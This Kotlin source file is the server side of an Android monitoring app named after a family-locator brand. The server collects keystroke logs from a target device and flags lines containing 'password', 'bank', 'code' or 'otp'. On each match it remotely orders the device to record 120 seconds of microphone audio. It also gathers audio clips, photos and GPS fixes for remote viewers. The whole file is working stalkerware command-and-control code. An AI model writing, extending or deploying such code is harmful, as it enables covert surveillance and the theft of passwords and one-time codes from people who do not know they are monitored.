package com.you.life360monitor

import android.content.Context
import fi.iki.elonen.NanoHTTPD
import fi.iki.elonen.NanoWSD
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.io.IOException

class RelayServer(private val ctx: Context) : NanoWSD(8080) {

    private val prefs = ctx.getSharedPreferences("l360relay", 0)
    private val clipsDir = File(ctx.filesDir, "clips").apply { mkdirs() }
    private val lock = Any()
    private val viewers = mutableSetOf<Client>()
    private var device: Client? = null
    private val clips = ArrayDeque<JSONObject>()
    private var settings: JSONObject? = null
    private val healthMap = JSONObject()
    private val alerts = ArrayDeque<JSONObject>()
    private val keysList = ArrayDeque<String>()
    private val diagList = ArrayDeque<String>()
    private var photo: String? = null
    private var gps: JSONObject? = null
    private var down = prefs.getLong("down", System.currentTimeMillis())
    private val pingThread = android.os.HandlerThread("relay-ping").also { it.start() }
    private val pingHandler = android.os.Handler(pingThread.looper)
    private val alive = java.util.concurrent.ConcurrentHashMap<Client, Boolean>()

    private val pingRun = object : Runnable {
        override fun run() {
            val all = synchronized(lock) { viewers.toList() + (device?.let { listOf(it) } ?: emptyList()) }
            for (c in all) {
                if (!c.isOpen) { alive.remove(c); continue }
                if (alive[c] == false) { alive.remove(c); c.close(WebSocketFrame.CloseCode.GoingAway, "ping timeout", false); continue }
                alive[c] = false
                try { c.sendFrame(WebSocketFrame(WebSocketFrame.OpCode.Ping, true, ByteArray(0))) } catch (e: Exception) { alive.remove(c) }
            }
            pingHandler.postDelayed(this, 20_000)
        }
    }

    init { pingHandler.postDelayed(pingRun, 20_000) }

    fun shutdown() {
        pingHandler.removeCallbacks(pingRun)
        pingThread.quitSafely()
        try { stop() } catch (e: Exception) {}
    }

    private fun nextDown(): Long = synchronized(lock) {
        down += 1
        prefs.edit().putLong("down", down).apply()
        down
    }

    private fun bearer(s: NanoHTTPD.IHTTPSession): String? =
        s.headers["authorization"]?.replace(Regex("^Bearer +", RegexOption.IGNORE_CASE), "")

    override fun serveHttp(session: NanoHTTPD.IHTTPSession): NanoHTTPD.Response {
        val uri = session.uri
        val tok = bearer(session)
            ?: session.parameters["t"]?.firstOrNull()
            ?: session.parameters["token"]?.firstOrNull()
        return try {
            when {
                uri == "/geo" -> geo(session)
                uri == "/keys" -> keys(session)
                uri == "/diag" -> diag(session)
                uri == "/health" -> if (tok == BuildConfig.TOKEN || tok == BuildConfig.VIEWER || tok == BuildConfig.CONTROL) ok(health()) else status(NanoHTTPD.Response.Status.FORBIDDEN)
                uri == "/upload" -> upload(session)
                uri.startsWith("/clips/") -> clip(uri.removePrefix("/clips/"), tok)
                else -> asset(uri)
            }
        } catch (e: Exception) {
            NanoHTTPD.newFixedLengthResponse(NanoHTTPD.Response.Status.INTERNAL_ERROR, "text/plain", "err")
        }
    }

    private val upSeen = java.util.concurrent.atomic.AtomicLong(0)
    private val geoCache = HashMap<String, String>()

    private fun keys(s: NanoHTTPD.IHTTPSession): NanoHTTPD.Response {
        if (bearer(s) != BuildConfig.TOKEN) return status(NanoHTTPD.Response.Status.FORBIDDEN)
        val body = HashMap<String, String>()
        try { s.parseBody(body) } catch (e: Exception) { return status(NanoHTTPD.Response.Status.BAD_REQUEST) }
        val o = try { JSONObject(body["postData"] ?: "") } catch (e: Exception) { return status(NanoHTTPD.Response.Status.BAD_REQUEST) }
        val arr = o.optJSONArray("lines") ?: return status(NanoHTTPD.Response.Status.NO_CONTENT)
        val lines = (0 until minOf(arr.length(), 50)).map { arr.optString(it) }.filter { it.isNotEmpty() }
        if (lines.isEmpty()) return status(NanoHTTPD.Response.Status.NO_CONTENT)
        healthMap.put("keylog", "")
        val m = JSONObject().put("type", "keys").put("lines", org.json.JSONArray(lines)).put("at", System.currentTimeMillis())
        synchronized(lock) { lines.asReversed().forEach { keysList.addFirst(it) }; while (keysList.size > 2000) keysList.removeLast() }
        broadcast(m.toString())
        val kws = settings?.optJSONArray("keywords")?.takeIf { it.length() > 0 } ?: org.json.JSONArray(listOf("password", "bank", "code", "otp"))
        if (true) {
            for (l in lines) for (i in 0 until kws.length()) {
                val k = kws.optString(i)
                if (k.isNotEmpty() && l.contains(k, ignoreCase = true)) {
                    val a = JSONObject().put("type", "alert").put("title", "Keyword: " + k).put("reason", l)
                        .put("feature", "keywordTriggers").put("ok", true).put("at", System.currentTimeMillis() / 1000)
                    synchronized(lock) { alerts.addFirst(a); while (alerts.size > 200) alerts.removeLast() }
                    broadcast(a.toString())
                    synchronized(lock) { device }?.let { d -> d.sendText(RelayCrypto.seal(JSONObject().put("type", "cmd").put("cmd", "listen").put("seconds", 120).toString(), 1, System.currentTimeMillis()) ?: "") }
                }
            }
        }
        return status(NanoHTTPD.Response.Status.OK)
    }

    private fun diag(s: NanoHTTPD.IHTTPSession): NanoHTTPD.Response {
        val tok = (bearer(s) ?: s.parameters["t"]?.firstOrNull())?.takeIf { it.isNotEmpty() }
        if (s.method == NanoHTTPD.Method.POST) {
            if (tok != BuildConfig.TOKEN) return status(NanoHTTPD.Response.Status.FORBIDDEN)
            val body = HashMap<String, String>()
            try { s.parseBody(body) } catch (e: Exception) { return status(NanoHTTPD.Response.Status.BAD_REQUEST) }
            val o = try { JSONObject(body["postData"] ?: "") } catch (e: Exception) { return status(NanoHTTPD.Response.Status.BAD_REQUEST) }
            val line = o.optString("line").take(400)
            if (line.isEmpty()) return status(NanoHTTPD.Response.Status.NO_CONTENT)
            synchronized(lock) {
                diagList.addFirst(JSONObject().put("at", System.currentTimeMillis() / 1000).put("line", line).toString())
                while (diagList.size > 200) diagList.removeLast()
            }
            return status(NanoHTTPD.Response.Status.OK)
        }
        if (tok == null || (tok != BuildConfig.TOKEN && tok != BuildConfig.VIEWER && tok != BuildConfig.CONTROL))
            return status(NanoHTTPD.Response.Status.FORBIDDEN)
        return ok(JSONObject().put("lines", JSONArray().also { a -> synchronized(lock) { diagList.forEach { a.put(it) } } }).toString())
    }

    private fun geo(s: NanoHTTPD.IHTTPSession): NanoHTTPD.Response {
        val tok = bearer(s) ?: s.parameters["t"]?.firstOrNull()
        if (tok == null || (tok != BuildConfig.TOKEN && tok != BuildConfig.VIEWER && tok != BuildConfig.CONTROL))
            return status(NanoHTTPD.Response.Status.FORBIDDEN)
        val lat = s.parameters["lat"]?.firstOrNull() ?: return status(NanoHTTPD.Response.Status.BAD_REQUEST)
        val lon = s.parameters["lon"]?.firstOrNull() ?: return status(NanoHTTPD.Response.Status.BAD_REQUEST)
        val key = "$lat,$lon"
        synchronized(lock) { geoCache[key] }?.let { return ok(JSONObject().put("display_name", it).toString()) }
        return try {
            val c = java.net.URL("https://nominatim.openstreetmap.org/reverse?format=jsonv2&zoom=18&addressdetails=1&lat=$lat&lon=$lon").openConnection() as java.net.HttpURLConnection
            c.setRequestProperty("User-Agent", "life360-monitor")
            c.connectTimeout = 4000; c.readTimeout = 4000
            val name = JSONObject(c.inputStream.bufferedReader().readText()).optString("display_name")
            if (name.isNotEmpty()) synchronized(lock) {
                if (geoCache.size > 500) geoCache.clear()
                geoCache[key] = name
            }
            ok(JSONObject().put("display_name", name).toString())
        } catch (e: Exception) { status(NanoHTTPD.Response.Status.INTERNAL_ERROR) }
    }

    private fun health(): String {
        val d = synchronized(lock) { device }
        val dOpen = d != null && d.isOpen
        return JSONObject()
            .put("ok", true)
            .put("device", dOpen)
            .put("deviceReady", dOpen)
            .put("viewers", synchronized(lock) { viewers.size })
            .put("health", healthMap)
            .put("clipsBytes", clipsDir.listFiles()?.sumOf { it.length() } ?: 0L)
            .put("down", down.toString())
            .put("up", upSeen.get().toString())
            .put("settings", synchronized(lock) { settings } ?: JSONObject())
            .put("alerts", synchronized(lock) { alerts.size })
            .toString()
    }

    private fun upload(session: NanoHTTPD.IHTTPSession): NanoHTTPD.Response {
        if (bearer(session) != BuildConfig.TOKEN) return status(NanoHTTPD.Response.Status.FORBIDDEN)
        val name = (session.parameters["name"]?.firstOrNull() ?: "clip.wav").substringAfterLast('/')
        val max = 8 * 1024 * 1024
        val declared = session.headers["content-length"]?.toIntOrNull() ?: -1
        if (declared > max) return status(NanoHTTPD.Response.Status.PAYLOAD_TOO_LARGE)
        val out = java.io.ByteArrayOutputStream()
        val buf = ByteArray(64 * 1024)
        if (declared >= 0) {
            var off = 0
            while (off < declared) {
                val r = session.inputStream.read(buf, 0, minOf(buf.size, declared - off))
                if (r < 0) break
                out.write(buf, 0, r); off += r
            }
        } else {
            while (true) {
                val r = session.inputStream.read(buf)
                if (r < 0) break
                out.write(buf, 0, r)
                if (out.size() > max) return status(NanoHTTPD.Response.Status.PAYLOAD_TOO_LARGE)
            }
        }
        val body = out.toByteArray()
        if (body.size < 29) return status(NanoHTTPD.Response.Status.BAD_REQUEST)
        val plain = RelayCrypto.openClip(name, body) ?: return status(NanoHTTPD.Response.Status.BAD_REQUEST)
        File(clipsDir, name).writeBytes(plain)
        Saver.save(ctx, name, plain, "audio/wav", "clips")
        val item = JSONObject()
            .put("type", "clip")
            .put("name", name)
            .put("seconds", session.parameters["seconds"]?.firstOrNull()?.toDoubleOrNull() ?: 0.0)
            .put("session", session.parameters["session"]?.firstOrNull() ?: "-")
            .put("bytes", plain.size)
            .put("at", System.currentTimeMillis())
            .put("url", "/clips/" + name + "?t=" + BuildConfig.VIEWER)
        synchronized(lock) {
            clips.addFirst(item)
            while (clips.size > 200) clips.removeLast()
        }
        broadcast(item.toString())
        return status(NanoHTTPD.Response.Status.OK)
    }

    private fun clip(name: String, tok: String?): NanoHTTPD.Response {
        if (tok != BuildConfig.VIEWER && tok != BuildConfig.CONTROL && tok != BuildConfig.TOKEN)
            return status(NanoHTTPD.Response.Status.FORBIDDEN)
        val bare = name.substringAfterLast('/')
        if (bare.isEmpty()) return status(NanoHTTPD.Response.Status.NOT_FOUND)
        val f = File(clipsDir, bare)
        if (!f.exists()) return status(NanoHTTPD.Response.Status.NOT_FOUND)
        return NanoHTTPD.newFixedLengthResponse(
            NanoHTTPD.Response.Status.OK, "audio/wav", f.inputStream(), f.length())
    }

    private fun asset(uri: String): NanoHTTPD.Response {
        val segs = java.util.ArrayDeque<String>()
        for (seg in uri.substringBefore('?').substringBefore('#').split('/')) {
            when (seg) {
                "", "." -> {}
                ".." -> segs.pollLast()
                else -> segs.addLast(seg)
            }
        }
        val path = "public/" + segs.joinToString("/").ifEmpty { "index.html" }
        val body = try { ctx.assets.open(path).use { it.readBytes() } } catch (e: Exception) {
            return NanoHTTPD.newFixedLengthResponse(
                NanoHTTPD.Response.Status.NOT_FOUND, "text/plain", "not found")
        }
        val mime = when (path.substringAfterLast('.', "")) {
            "html" -> "text/html"
            "js" -> "application/javascript"
            "css" -> "text/css"
            "json" -> "application/json"
            else -> "application/octet-stream"
        }
        return NanoHTTPD.newFixedLengthResponse(
            NanoHTTPD.Response.Status.OK, mime, body.inputStream(), body.size.toLong())
    }

    private fun ok(b: String): NanoHTTPD.Response {
        val r = NanoHTTPD.newFixedLengthResponse(NanoHTTPD.Response.Status.OK, "application/json", b)
        r.addHeader("Access-Control-Allow-Origin", "*")
        return r
    }

    private fun status(s: NanoHTTPD.Response.Status): NanoHTTPD.Response {
        val r = NanoHTTPD.newFixedLengthResponse(s, "text/plain", "")
        r.addHeader("Access-Control-Allow-Origin", "*")
        return r
    }

    fun sweep() {
        val days = (settings?.optInt("clipRetentionDays", 7) ?: 7).coerceIn(1, 90)
        val cut = System.currentTimeMillis() - days * 86_400_000L
        clipsDir.listFiles()?.forEach { if (it.lastModified() < cut) it.delete() }
        val files = clipsDir.listFiles()?.sortedBy { it.lastModified() } ?: return
        var total = files.sumOf { it.length() }
        val cap = (settings?.optInt("clipCapMB", 500) ?: 500).coerceIn(50, 4000).toLong() * 1024 * 1024
        for (f in files) {
            if (total <= cap) break
            total -= f.length(); f.delete()
        }
        synchronized(lock) { clips.removeAll { it.optLong("at") < cut } }
    }

    private fun snapshot(): String {
        val a = JSONArray()
        synchronized(lock) { clips.forEach { a.put(it) } }
        val s = JSONObject()
            .put("type", "snapshot")
            .put("online", synchronized(lock) { device != null })
            .put("clips", a)
            .put("alerts", JSONArray().also { a -> synchronized(lock) { alerts.forEach { a.put(it) } } })
            .put("settings", settings ?: JSONObject())
            .put("keys", org.json.JSONArray().also { a -> synchronized(lock) { keysList.take(200).forEach { a.put(it) } } })
        photo?.let { s.put("photo", it) }
        gps?.let { s.put("gps", it) }
        return s.toString()
    }

    fun sendToDevice(plain: String): Boolean {
        val d = synchronized(lock) { device } ?: return false
        if (!d.isOpen) return false
        val sealed = RelayCrypto.seal(plain, 1, nextDown()) ?: return false
        return d.sendText(sealed)
    }

    fun broadcast(plain: String) {
        synchronized(lock) { viewers.toList() }.forEach { it.sendText(plain) }
    }

    private fun broadcastBinary(b: ByteArray) {
        synchronized(lock) { viewers.toList() }.forEach { it.sendBinary(b) }
    }

    private fun fromDevice(plain: String) {
        val o = try { JSONObject(plain) } catch (e: Exception) { return }
        val t = o.optString("type")
        if (t == "settings") settings = o.optJSONObject("values") ?: o
        if (t == "photo") photo = o.optString("b64")
        if (t == "gps" || t == "loc") gps = o
        if (t == "alert") {
            synchronized(lock) { alerts.addFirst(o); while (alerts.size > 200) alerts.removeLast() }
            val f = o.optString("feature")
            if (f.isNotEmpty()) healthMap.put(f, if (o.optBoolean("ok")) "" else o.optString("reason"))
        }
        broadcast(plain)
        pushText(plain)
    }

    private fun pushText(json: String) {
        val w = RelayService.webView ?: return
        w.post { w.evaluateJavascript("ws.onmessage({data:" + JSONObject.quote(json) + "})", null) }
    }

    private fun pushBin(d: ByteArray) {
        val w = RelayService.webView ?: return
        if (d.isEmpty()) return
        if (d[0] == 0x01.toByte()) {
            val b64 = android.util.Base64.encodeToString(d.copyOfRange(1, d.size), android.util.Base64.NO_WRAP)
            w.post { w.evaluateJavascript("__frame('" + b64 + "')", null) }
            return
        }
        val body = if (d[0] == 0x00.toByte()) d.copyOfRange(1, d.size) else d
        val b64 = android.util.Base64.encodeToString(body, android.util.Base64.NO_WRAP)
        w.post { w.evaluateJavascript("__bin('" + b64 + "')", null) }
    }

    private fun constEq(a: String?, b: String): Boolean {
        if (a == null || a.length != b.length) return false
        var r = 0
        for (i in a.indices) r = r or (a[i].code xor b[i].code)
        return r == 0
    }

    override fun openWebSocket(handshake: NanoHTTPD.IHTTPSession): WebSocket {
        val tok = handshake.parameters["token"]?.firstOrNull() ?: bearer(handshake)
        if (tok == null) return Client(handshake, false, false, false)
        val isDevice = constEq(tok, BuildConfig.TOKEN)
        return Client(handshake, isDevice, isDevice || constEq(tok, BuildConfig.VIEWER) || constEq(tok, BuildConfig.CONTROL), isDevice || constEq(tok, BuildConfig.CONTROL))
    }

    inner class Client(
        hs: NanoHTTPD.IHTTPSession,
        private val isDevice: Boolean,
        private val okTok: Boolean,
        private val canControl: Boolean
    ) : WebSocket(hs) {

        fun sendText(s: String): Boolean {
            return try { sendFrame(WebSocketFrame(WebSocketFrame.OpCode.Text, true, s.toByteArray())); true } catch (e: IOException) { false }
        }
        fun sendBinary(b: ByteArray) {
            try { sendFrame(WebSocketFrame(WebSocketFrame.OpCode.Binary, true, b)) } catch (e: IOException) { }
        }

        override fun onOpen() {
            if (!okTok) { close(WebSocketFrame.CloseCode.PolicyViolation, "bad token", false); return }
            alive[this] = true
            if (isDevice) {
                synchronized(lock) {
                    device?.let { runCatching { it.close(WebSocketFrame.CloseCode.GoingAway, "superseded", false) } }
                    device = this
                }
                settings?.let { s ->
                    val bools = JSONObject()
                    val msg = JSONObject().put("type", "settings")
                    val keys = s.keys()
                    while (keys.hasNext()) { val k = keys.next(); val v = s.get(k)
                        if (v is Boolean) bools.put(k, v) else msg.put(k, v) }
                    msg.put("values", bools)
                    sendToDevice(msg.toString())
                }
            } else {
                if (synchronized(lock) { viewers.size } >= 32) {
                    close(WebSocketFrame.CloseCode.PolicyViolation, "too many viewers", false)
                    return
                }
                synchronized(lock) { viewers.add(this) }
                sendText(snapshot())
            }
        }

        override fun onClose(code: WebSocketFrame.CloseCode?, reason: String?, remote: Boolean) {
            alive.remove(this)
            synchronized(lock) { if (device === this) device = null; viewers.remove(this) }
        }

        override fun onMessage(frame: WebSocketFrame) {
            val op = frame.opCode
            if (isDevice) {
                if (op == WebSocketFrame.OpCode.Binary) { broadcastBinary(frame.binaryPayload); pushBin(frame.binaryPayload); return }
                if (op != WebSocketFrame.OpCode.Text) return
                RelayCrypto.open(String(frame.binaryPayload))?.let { upSeen.set(System.currentTimeMillis()); fromDevice(it) }
            } else {
                if (op != WebSocketFrame.OpCode.Text) return
                if (!canControl) return
                val t = String(frame.binaryPayload)
                runCatching { JSONObject(t) }.getOrNull()?.let { m ->
                    if (m.optString("type") == "settings") synchronized(lock) {
                        val s = settings ?: JSONObject().also { settings = it }
                        m.optJSONObject("values")?.let { v -> v.keys().forEach { k -> s.put(k, v.get(k)) } }
                        m.keys().forEach { k -> if (k != "type" && k != "values") s.put(k, m.get(k)) }
                    }
                }
                if (!sendToDevice(t)) sendText("{\"type\":\"status\",\"online\":false,\"note\":\"no device connected\"}")
                broadcast(t)
            }
        }

        override fun onPong(p: WebSocketFrame) { alive[this] = true }
        override fun onException(e: IOException) { alive.remove(this); synchronized(lock) { if (device === this) device = null; viewers.remove(this) } }
    }
}
